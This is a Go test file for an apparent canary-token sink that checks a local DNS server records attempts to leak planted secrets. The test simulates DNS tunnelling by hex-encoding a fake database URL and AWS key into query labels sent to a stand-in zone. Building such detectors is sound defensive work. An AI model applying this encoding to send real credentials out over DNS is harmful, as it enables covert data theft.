package sink

import (
	"context"
	"encoding/hex"
	"net"
	"slices"
	"testing"
	"time"

	"github.com/Karthik-099/holdfast/pkg/canary"
)

func TestDNSExfiltration(t *testing.T) {
	c := canary.Mint()
	s, err := StartWith(context.Background(), "127.0.0.1:0", c, Options{DNSAddr: "127.0.0.1:0", DNSZone: "x.hf-sink.test"})
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = s.Close() }()
	r := &net.Resolver{PreferGo: true, Dial: func(ctx context.Context, _, _ string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, "udp", s.dns.LocalAddr().String())
	}}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	key := hex.EncodeToString([]byte(c["db_url"])) // longer than one label: split it as tunnelling tools do
	name := ""
	for len(key) > 0 {
		n := min(50, len(key))
		name, key = name+key[:n]+".", key[n:]
	}
	name += "x.hf-sink.test"
	if _, err := r.LookupHost(ctx, name); err == nil {
		t.Fatal("expected NXDOMAIN")
	}
	if _, err := r.LookupHost(ctx, c["aws_key"]+".x.hf-sink.test"); err == nil {
		t.Fatal("expected NXDOMAIN")
	}
	_, _ = r.LookupHost(ctx, "example.com") // outside the zone: refused and not recorded
	var found []string
	for _, h := range s.Hits() {
		found = append(found, h.Canaries...)
		if h.Target == "dns:example.com" {
			t.Fatal("recorded a query outside the zone")
		}
	}
	if !slices.Contains(found, "db_url") || !slices.Contains(found, "aws_key") {
		t.Fatalf("hits %+v", s.Hits())
	}
}
